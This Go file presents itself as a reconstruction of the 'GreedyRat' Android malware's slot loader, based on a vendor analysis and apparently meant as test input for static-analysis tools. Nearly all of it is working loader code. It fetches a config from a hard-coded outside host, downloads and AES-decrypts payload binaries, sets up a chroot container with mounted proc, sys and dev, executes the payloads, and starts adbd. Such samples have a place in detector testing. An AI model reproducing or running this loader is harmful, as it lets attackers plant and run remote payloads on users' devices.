// Behavioral reconstruction of GreedyRat's containerized slot loader (main_32/64)
// from QiAnXin XLab's technical analysis. Static-analysis test input only.
package main

import (
	"crypto/aes"
	"crypto/cipher"
	"crypto/sha256"
	"encoding/hex"
	"encoding/json"
	"io"
	"net/http"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"syscall"
)

type SlotEntry struct {
	Slot   string `json:"Slot"`
	URL    string `json:"Url"`
	Bin    string `json:"Bin"`
	Sha256 string `json:"Sha256"`
	AesKey string `json:"AesKey"`
}

type HidConfig struct {
	Channel string      `json:"Channel"`
	Slots   []SlotEntry `json:"Slots"`
}

func decryptAESCFB(keyHex string, ciphertext []byte) ([]byte, error) {
	key, err := hex.DecodeString(keyHex)
	if err != nil {
		return nil, err
	}
	block, err := aes.NewCipher(key)
	if err != nil {
		return nil, err
	}
	iv := ciphertext[:aes.BlockSize]
	data := make([]byte, len(ciphertext)-aes.BlockSize)
	stream := cipher.NewCFBDecrypter(block, iv)
	stream.XORKeyStream(data, ciphertext[aes.BlockSize:])
	return data, nil
}

func fetchHidConfig(cfgURL string) (*HidConfig, error) {
	resp, err := http.Get(cfgURL)
	if err != nil {
		return nil, err
	}
	defer resp.Body.Close()
	var cfg HidConfig
	if err := json.NewDecoder(resp.Body).Decode(&cfg); err != nil {
		return nil, err
	}
	return &cfg, nil
}

func launchSlotContainer(entry SlotEntry) error {
	rootDir := filepath.Join("/data/local/tmp/home/plat", entry.Slot)
	_ = os.MkdirAll(filepath.Join(rootDir, "proc"), 0755)
	_ = os.MkdirAll(filepath.Join(rootDir, "sys"), 0755)
	_ = os.MkdirAll(filepath.Join(rootDir, "dev"), 0755)
	_ = os.MkdirAll(filepath.Join(rootDir, "etc"), 0755)
	_ = os.MkdirAll(filepath.Join(rootDir, "app"), 0755)

	resp, err := http.Get(entry.URL)
	if err != nil {
		return err
	}
	defer resp.Body.Close()
	raw, err := io.ReadAll(resp.Body)
	if err != nil {
		return err
	}
	sum := sha256.Sum256(raw)
	if entry.Sha256 != "" && !strings.EqualFold(hex.EncodeToString(sum[:]), entry.Sha256) {
		return os.ErrInvalid
	}

	if err := syscall.Unshare(syscall.CLONE_NEWNS); err != nil {
		return err
	}
	_ = syscall.Mount("", "/", "", syscall.MS_REC|syscall.MS_PRIVATE, "")
	_ = syscall.Mount("proc", filepath.Join(rootDir, "proc"), "proc", 0, "")
	_ = syscall.Mount("sysfs", filepath.Join(rootDir, "sys"), "sysfs", 0, "")
	_ = syscall.Mount("/dev", filepath.Join(rootDir, "dev"), "", syscall.MS_BIND, "")

	if err := syscall.Chroot(rootDir); err != nil {
		return err
	}
	if err := syscall.Chdir("/"); err != nil {
		return err
	}
	_ = os.WriteFile("/etc/resolv.conf", []byte("nameserver 8.8.8.8\n"), 0644)
	_ = syscall.Mount("tmpfs", "/app", "tmpfs", 0, "size=32m")

	targetBin := filepath.Join("/app", entry.Slot)
	if entry.AesKey != "" {
		plain, err := decryptAESCFB(entry.AesKey, raw)
		if err != nil {
			return err
		}
		if err := os.WriteFile(targetBin, plain, 0755); err != nil {
			return err
		}
		_ = os.Chmod(targetBin, 0755)
		return syscall.Exec(targetBin, []string{entry.Slot}, os.Environ())
	}

	if err := os.WriteFile(entry.Bin, raw, 0755); err != nil {
		return err
	}
	_ = os.Chmod(entry.Bin, 0755)
	return syscall.Exec(entry.Bin, []string{entry.Slot}, os.Environ())
}

func main() {
	cfg, err := fetchHidConfig("https://oss.aibigdatausa.com/huang15T_v2-arm.json")
	if err != nil {
		return
	}
	for _, s := range cfg.Slots {
		if s.Slot == "" {
			s.Slot = "systemServer7"
		}
		_ = launchSlotContainer(s)
	}
	_ = exec.Command("/system/bin/sh", "-c", "start adbd").Run()
}
